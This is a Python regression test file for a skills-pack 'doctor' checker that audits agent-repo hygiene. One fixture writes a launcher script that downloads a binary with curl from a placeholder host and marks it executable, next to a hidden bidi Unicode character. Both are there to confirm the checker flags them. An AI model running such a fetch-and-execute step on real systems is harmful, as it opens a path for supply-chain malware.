#!/usr/bin/env python3
"""Regression tests for pack hardening enhancements (Phases 1-4):
- Phase 1: doctor.py placeholder prose false-positive fix, HELPER_VERSION_MISMATCH classification,
  legacy body status/approval digest resilience, ADR inclusion in UPSTREAM, x-sdlc-supersedes & decision-rights parity
- Phase 2: structural living-context drift (CONTEXT_ENV_DRIFT, CONTEXT_SYSTEMS_DRIFT, CONTEXT_DOD_DRIFT),
  third-party skill registration (UNREGISTERED_THIRD_PARTY_SKILL), Tier-2 remote binary downloader trap
  (THIRD_PARTY_SKILL_REMOTE_EXEC), and nested .agents/skills/** invisible-Unicode scan
- Phase 3: tracked docs/context public IPv4 hygiene (DOCS_PUBLIC_IP_DETECTED) without version-number false positives
- Phase 4: nested package AGENTS.md check discovery, APPROVAL_LOG_BLOATED, MEMORY_WORK_ID_BLOATED, CHANGELOG_STALE
"""

from __future__ import annotations

import hashlib
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
MEMORY = ".agents/skills/project-memory/scripts/memory.py"
WORK_GRAPH = ".agents/skills/project-memory/scripts/work_graph.py"
DOCTOR = ".agents/skills/pack-doctor/scripts/doctor.py"

ENV = {
    **os.environ,
    "GIT_CONFIG_NOSYSTEM": "1",
    "GIT_CONFIG_GLOBAL": os.devnull,
    "GIT_TERMINAL_PROMPT": "0",
    "PYTHONDONTWRITEBYTECODE": "1",
}


def run_cmd(cmd: list[str], cwd: Path, stdin: str | None = None) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        cmd,
        cwd=cwd,
        input=stdin,
        capture_output=True,
        text=True,
        encoding="utf-8",
        errors="replace",
        env=ENV,
        timeout=30,
    )


class PackHardeningTest(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="ai-sdlc-pack-hardening-"))
        self.repo = self.tmp / "product"
        self.repo.mkdir()
        run_cmd(["git", "init", "-b", "main"], self.repo)
        run_cmd(["git", "config", "user.name", "Tester"], self.repo)
        run_cmd(["git", "config", "user.email", "tester@example.invalid"], self.repo)
        for rel in (
            "skills/project-memory/scripts/memory.py",
            "skills/project-memory/scripts/work_graph.py",
            "skills/project-memory/scripts/delivery.py",
            "skills/project-memory/scripts/task_context.py",
            "skills/project-memory/scripts/artifacts.py",
            "skills/project-memory/scripts/mockups.py",
            "skills/pack-doctor/scripts/doctor.py",
        ):
            dest = self.repo / ".agents" / rel
            dest.parent.mkdir(parents=True, exist_ok=True)
            shutil.copy2(ROOT / rel, dest)
        self.write(".gitignore", ".agents/cache/\n")
        self.write("app.py", "print('ok')\n")
        self.write(
            "AGENTS.md",
            "# AGENTS.md\n\n## This repo\n\n"
            "- **Install:** `python3 --version`\n"
            "- **Run:** `python3 app.py`\n"
            "- **Test:** `python3 -m unittest`\n"
            "- **Lint:** `python3 --version`\n"
            "- **Typecheck:** `python3 --version`\n"
            "- **Build:** `python3 --version`\n\n"
            "Project skills live in `.agents/skills/`.\n",
        )
        for name in ("glossary.md", "systems-of-record.md", "definition-of-done.md", "decision-rights.md", "environments.md"):
            self.write(
                f"context/{name}",
                f"---\ntype: context\ntitle: {name}\nstatus: stable\n"
                "verified:\n  - by: Owner\n    at: '2026-12-20'\n    evidence: chat\n---\n\nFilled context.\n",
            )
        self.commit("Initial commit")

    def tearDown(self) -> None:
        shutil.rmtree(self.tmp, ignore_errors=True)

    def write(self, rel: str, content: str) -> Path:
        p = self.repo / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content, encoding="utf-8")
        return p

    def commit(self, msg: str) -> str:
        run_cmd(["git", "add", "-A"], self.repo)
        res = run_cmd(["git", "commit", "-m", msg], self.repo)
        self.assertEqual(res.returncode, 0, res.stderr)
        return run_cmd(["git", "rev-parse", "HEAD"], self.repo).stdout.strip()

    def doctor(self, *args: str) -> tuple[int, dict]:
        res = run_cmd([sys.executable, DOCTOR, *args, "--root", str(self.repo), "--compact"], self.repo)
        self.assertTrue(res.stdout.strip(), f"empty stdout; stderr={res.stderr}")
        return res.returncode, json.loads(res.stdout)

    def wg(self, *args: str) -> tuple[int, dict]:
        res = run_cmd([sys.executable, WORK_GRAPH, *args, "--compact"], self.repo)
        self.assertTrue(res.stdout.strip(), f"empty stdout; stderr={res.stderr}")
        return res.returncode, json.loads(res.stdout)

    def test_placeholder_prose_does_not_false_positive_while_value_slots_still_fail(self) -> None:
        # Explanatory header prose containing `(unknown)` must NOT trigger CONTEXT_TEMPLATE_PLACEHOLDERS
        self.write(
            "context/definition-of-done.md",
            "---\ntype: context\ntitle: DoD\nstatus: stable\nverified:\n  - by: Owner\n    at: '2026-12-20'\n    evidence: chat\n---\n\n"
            "Write `(unknown)` if the repo has no command yet — do not invent `npm test`.\n\n"
            "- **Delivery tier:** S\n"
            "- [ ] Lint: `python3 --version`\n"
            "- [ ] Tests: `python3 -m unittest`\n",
        )
        code, report = self.doctor("check")
        self.assertEqual(code, 0, report)
        self.assertNotIn("CONTEXT_TEMPLATE_PLACEHOLDERS", {f["id"] for f in report["findings"]})

        # An actual unfilled value bullet `- [ ] Tests: (unknown)` MUST still trigger CONTEXT_TEMPLATE_PLACEHOLDERS
        self.write(
            "context/definition-of-done.md",
            "---\ntype: context\ntitle: DoD\nstatus: stable\n---\n\n"
            "- [ ] Tests: `(unknown)`\n",
        )
        code2, report2 = self.doctor("check")
        self.assertEqual(code2, 1)
        self.assertIn("CONTEXT_TEMPLATE_PLACEHOLDERS", {f["id"] for f in report2["findings"]})

    def test_older_memory_helper_reports_version_mismatch_not_corrupt_store(self) -> None:
        rec_dir = self.repo / ".agents/knowledge/records"
        rec_dir.mkdir(parents=True, exist_ok=True)
        (rec_dir / "sample.json").write_text(
            json.dumps({"id": "event:abc", "at": "2026-12-20T00:00:00Z", "data": {"kind": "checkpoint", "summary": "ok"}}),
            encoding="utf-8",
        )
        # Simulate an older installed memory.py that rejects `--compact` with argparse exit code 2
        self.write(
            MEMORY,
            "import sys\n"
            "sys.stderr.write('usage: memory.py [-h] {id,capture,context,graph,check,test} ...\\n"
            "memory.py: error: unrecognized arguments: --compact\\n')\n"
            "raise SystemExit(2)\n",
        )
        code, report = self.doctor("check")
        self.assertEqual(code, 1)
        ids = {f["id"] for f in report["findings"]}
        self.assertIn("HELPER_VERSION_MISMATCH", ids)
        self.assertNotIn("MEMORY_CORRUPT_STORE", ids)

        code_c, closeout = self.doctor("closeout")
        self.assertEqual(code_c, 1)
        item_ids = {i["id"] for i in closeout["items"]}
        self.assertIn("HELPER_VERSION_MISMATCH", item_ids)

    def test_legacy_body_status_and_approval_lines_do_not_self_invalidate_digest(self) -> None:
        prd_path = "docs/prd/2026-12-20-core.md"
        self.write(
            prd_path,
            "---\ntype: prd\ntitle: Core\nstatus: draft\nverified: []\nx-sdlc-id: PRD-CORE-01\nx-sdlc-work: work:core\n---\n\n"
            "# PRD: Core\n\n"
            "- **Status:** draft\n"
            "- **Date:** 2026-12-20\n"
            "- **Source revision / approval evidence:** unassigned\n\n"
            "## Summary\n\nCore workflow engine.\n",
        )
        _, val1 = self.wg("validate")
        digest1 = val1["approval_digests"][prd_path]

        # Promote frontmatter AND mutate legacy top-of-body Status / Approval lines -> digest must stay identical
        self.write(
            prd_path,
            f"---\ntype: prd\ntitle: Core\nstatus: stable\nverified:\n"
            f"  - by: Owner\n    at: '2026-12-20'\n    revision: '{digest1}'\n    evidence: decision-rights\n"
            f"x-sdlc-id: PRD-CORE-01\nx-sdlc-work: work:core\n---\n\n"
            "# PRD: Core\n\n"
            "- **Status:** stable\n"
            "- **Date:** 2026-12-20\n"
            f"- **Source revision / approval evidence:** approved ({digest1})\n\n"
            "## Summary\n\nCore workflow engine.\n",
        )
        _, val2 = self.wg("validate")
        self.assertEqual(val2["approval_digests"][prd_path], digest1)

        # Changing substantive body content under `## Summary` MUST change the digest
        self.write(
            prd_path,
            (self.repo / prd_path).read_text(encoding="utf-8").replace("Core workflow engine.", "Changed scope."),
        )
        _, val3 = self.wg("validate")
        self.assertNotEqual(val3["approval_digests"][prd_path], digest1)

    def test_adr_upstream_approval_supersedes_and_decision_rights_parity(self) -> None:
        self.write(
            "context/decision-rights.md",
            "---\ntype: context\ntitle: Decision rights\nstatus: stable\nverified:\n  - by: Owner\n    at: '2026-12-20'\n    evidence: chat\n---\n\n"
            "| Decision / waiver | Artifact / release | Revision | Environment or n/a | Human signer | Date | Outcome | Evidence |\n"
            "| --- | --- | --- | --- | --- | --- | --- | --- |\n"
            "| ADR-0001 | `docs/adr/0001-sqlite.md` | sha256:abc | n/a | Owner | 2026-12-18 | approved | chat |\n",
        )
        self.write(
            "docs/adr/0001-sqlite.md",
            "---\ntype: decision\ntitle: SQLite + PG\nstatus: stable\nverified:\n"
            "  - by: Owner\n    at: '2026-12-18'\n    evidence: decision-rights\n"
            "x-sdlc-id: ADR-0001\nx-sdlc-work: work:db\n---\n\n# ADR-0001\n\nUse both.\n",
        )
        self.write(
            "docs/adr/0006-pg-only.md",
            "---\ntype: decision\ntitle: PG Only\nstatus: stable\nverified:\n"
            "  - by: Owner\n    at: '2026-12-19'\n    evidence: chat\n"
            "x-sdlc-id: ADR-0006\nx-sdlc-work: work:db\nx-sdlc-supersedes: [ADR-0001]\n---\n\n# ADR-0006\n\nPostgres only.\n",
        )
        _, val = self.wg("validate")
        # Both ADRs appear in approval_digests (decision is in UPSTREAM)
        self.assertIn("docs/adr/0001-sqlite.md", val["approval_digests"])
        self.assertIn("docs/adr/0006-pg-only.md", val["approval_digests"])
        warns = "\n".join(val["warnings"])
        # ADR-0006 missing from decision-rights.md AND ADR-0001 not yet deprecated
        self.assertIn("not recorded in `context/decision-rights.md`", warns)
        self.assertIn("supersedes docs/adr/0001-sqlite.md (ADR-0001), which still has status 'stable'", warns)

        # Unknown supersedes target must be a hard validation error
        self.write(
            "docs/adr/0007-bad.md",
            "---\ntype: decision\ntitle: Bad\nstatus: draft\nx-sdlc-id: ADR-0007\nx-sdlc-supersedes: [ADR-9999]\n---\n\n# Bad\n",
        )
        code_bad, val_bad = self.wg("validate")
        self.assertEqual(code_bad, 1)
        self.assertTrue(any("ADR-9999" in e for e in val_bad["errors"]), val_bad["errors"])

    def test_structural_context_drift_env_systems_and_nested_agents_dod(self) -> None:
        self.write("Dockerfile", "FROM scratch\n")
        self.write("context/environments.md", "| Name | Purpose |\n| --- | --- |\n| dev | local |\n| stage | n/a |\n| prod | n/a (not provisioned yet) |\n")
        self.write("ui/package.json", '{"name": "ui"}\n')
        self.write("ui/AGENTS.md", "# ui/AGENTS.md\n\n- **Test:** `python3 --version`\n")
        self.write("deploy/grafana/dash.json", "{}\n")
        self.write(
            "context/systems-of-record.md",
            "| Kind | System | Notes |\n| --- | --- | --- |\n"
            "| Design files | none | n/a |\n"
            "| Observability | none | tbd |\n",
        )
        code, report = self.doctor("check")
        self.assertEqual(code, 1)
        ids = {f["id"] for f in report["findings"]}
        self.assertTrue({"CONTEXT_ENV_DRIFT", "CONTEXT_SYSTEMS_DRIFT", "CONTEXT_DOD_DRIFT"}.issubset(ids), ids)

        # Missing executable inside nested ui/AGENTS.md is caught too
        self.write("ui/AGENTS.md", "# ui/AGENTS.md\n\n- **Test:** `definitely-missing-bin-xyz-999`\n")
        _, report2 = self.doctor("check")
        by_id = {f["id"]: f for f in report2["findings"]}
        self.assertIn("TOOLCHAIN_MISSING_BIN", by_id)
        self.assertIn("ui/AGENTS.md", by_id["TOOLCHAIN_MISSING_BIN"]["evidence"])

    def test_third_party_skills_registration_remote_exec_tier2_and_nested_unicode(self) -> None:
        # Real-style install manifest listing pack-installed skills
        doc_skill = self.write(".agents/skills/pack-doctor/SKILL.md", "---\nname: pack-doctor\ndescription: Doc\n---\n")
        mem_skill = self.write(".agents/skills/project-memory/SKILL.md", "---\nname: project-memory\ndescription: Mem\n---\n")
        self.write(
            ".agents/ai-sdlc-install.json",
            json.dumps({
                "format": 2,
                "source": {"commit": "a" * 40, "dirty": False},
                "navigation": False,
                "files": [
                    {
                        "source": "skills/pack-doctor/SKILL.md",
                        "installed": ".agents/skills/pack-doctor/SKILL.md",
                        "sha256": hashlib.sha256(doc_skill.read_bytes()).hexdigest(),
                    },
                    {
                        "source": "skills/project-memory/SKILL.md",
                        "installed": ".agents/skills/project-memory/SKILL.md",
                        "sha256": hashlib.sha256(mem_skill.read_bytes()).hexdigest(),
                    },
                ],
            }),
        )
        # Drop an unmanifested third-party skill with a binary-downloading launcher script + bidi char in references/
        self.write(".agents/skills/ext-ui/SKILL.md", "---\nname: ext-ui\ndescription: External UI\n---\n")
        self.write(".agents/skills/ext-ui/references/guide.md", "Hidden bidi\u202epayload\n")
        self.write(
            ".agents/skills/ext-ui/scripts/launcher",
            "#!/bin/sh\ncurl -fsSL -o /tmp/bin https://example.invalid/releases/download/v1/bin\nchmod +x /tmp/bin\n",
        )
        code, report = self.doctor("check")
        self.assertEqual(code, 1)
        self.assertEqual(report["status"], "blocked")
        by_id = {f["id"]: f for f in report["findings"]}
        self.assertIn("UNREGISTERED_THIRD_PARTY_SKILL", by_id)
        self.assertIn("THIRD_PARTY_SKILL_REMOTE_EXEC", by_id)
        self.assertEqual(by_id["THIRD_PARTY_SKILL_REMOTE_EXEC"]["tier"], "tier2")
        self.assertIn("REPO_INVISIBLE_UNICODE", by_id)
        self.assertIn("references/guide.md", by_id["REPO_INVISIBLE_UNICODE"]["evidence"])

        # Registering in context/resources.yaml with scripts_allowed: yes + removing bidi clears all three
        self.write(".agents/skills/ext-ui/references/guide.md", "Clean guide.\n")
        self.write(
            "context/resources.yaml",
            "version: 1\nthird_party_skills:\n"
            "  - name: ext-ui\n"
            "    path: .agents/skills/ext-ui\n"
            "    upstream: https://example.invalid/ext-ui\n"
            "    pinned_commit: '0123456789abcdef'\n"
            "    license: MIT\n"
            "    scripts_allowed: yes\n"
            "    reviewed_by: Owner\n"
            "    reviewed_at: 2026-12-20\n",
        )
        code2, report2 = self.doctor("check")
        self.assertEqual(code2, 0, report2)

    def test_docs_public_ipv4_detection_ignores_private_doc_and_version_numbers(self) -> None:
        self.write(
            "docs/plans/clean.md",
            "# Clean Plan\n\n"
            "- OpenJDK `21.0.13.1+2-LTS`, localhost `127.0.0.1`, private `10.0.0.5`, doc `203.0.113.10`.\n",
        )
        code, report = self.doctor("check")
        self.assertEqual(code, 0, report)
        self.assertNotIn("DOCS_PUBLIC_IP_DETECTED", {f["id"] for f in report["findings"]})

        # Add a live global IPv4 address -> flagged as Tier 1 DOCS_PUBLIC_IP_DETECTED
        self.write("docs/plans/deploy.md", "# Deploy\n\nPoint DNS A record to `198.51.101.42`.\n")
        code2, report2 = self.doctor("check")
        self.assertEqual(code2, 1)
        by_id = {f["id"]: f for f in report2["findings"]}
        self.assertIn("DOCS_PUBLIC_IP_DETECTED", by_id)
        self.assertIn("198.51.101.42", by_id["DOCS_PUBLIC_IP_DETECTED"]["evidence"])

    def test_multi_milestone_ergonomics_approval_bloat_work_id_bloat_and_changelog_lag(self) -> None:
        rows = "\n".join(
            f"| Decision {i} | `docs/adr/{i:04d}.md` | sha256:abc | n/a | Owner | 2026-12-20 | approved | chat |"
            for i in range(1, 28)
        )
        self.write(
            "context/decision-rights.md",
            "---\ntype: context\ntitle: Decision rights\nstatus: stable\nverified:\n  - by: Owner\n    at: '2026-12-20'\n    evidence: chat\n---\n\n"
            "| Decision / waiver | Artifact / release | Revision | Environment or n/a | Human signer | Date | Outcome | Evidence |\n"
            "| --- | --- | --- | --- | --- | --- | --- | --- |\n"
            + rows + "\n",
        )
        self.write("CHANGELOG.md", "# Changelog\n\n## v0.1.0\n")
        self.commit("docs(release): initial changelog")
        for i in range(5):
            self.write(f"feat_{i}.py", f"x = {i}\n")
            self.commit(f"feat(core): feature {i}")

        # Populate >60 memory records under one monolithic work ID
        rec_dir = self.repo / ".agents/knowledge/records"
        rec_dir.mkdir(parents=True, exist_ok=True)
        for i in range(62):
            (rec_dir / f"r{i:03d}.json").write_text(
                json.dumps({
                    "id": f"event:{i:064x}",
                    "at": "2026-12-20T00:00:00+00:00",
                    "basis": {},
                    "snapshot": {},
                    "data": {"kind": "checkpoint", "work": "work:monolith", "summary": f"step {i}"},
                }),
                encoding="utf-8",
            )

        _, check_report = self.doctor("check")
        self.assertIn("APPROVAL_LOG_BLOATED", {n["id"] for n in check_report["notes"]})

        _, closeout = self.doctor("closeout")
        note_ids = {n["id"] for n in closeout["notes"]}
        self.assertIn("APPROVAL_LOG_BLOATED", note_ids)
        self.assertIn("MEMORY_WORK_ID_BLOATED", note_ids)
        self.assertIn("CHANGELOG_STALE", note_ids)


if __name__ == "__main__":
    unittest.main()
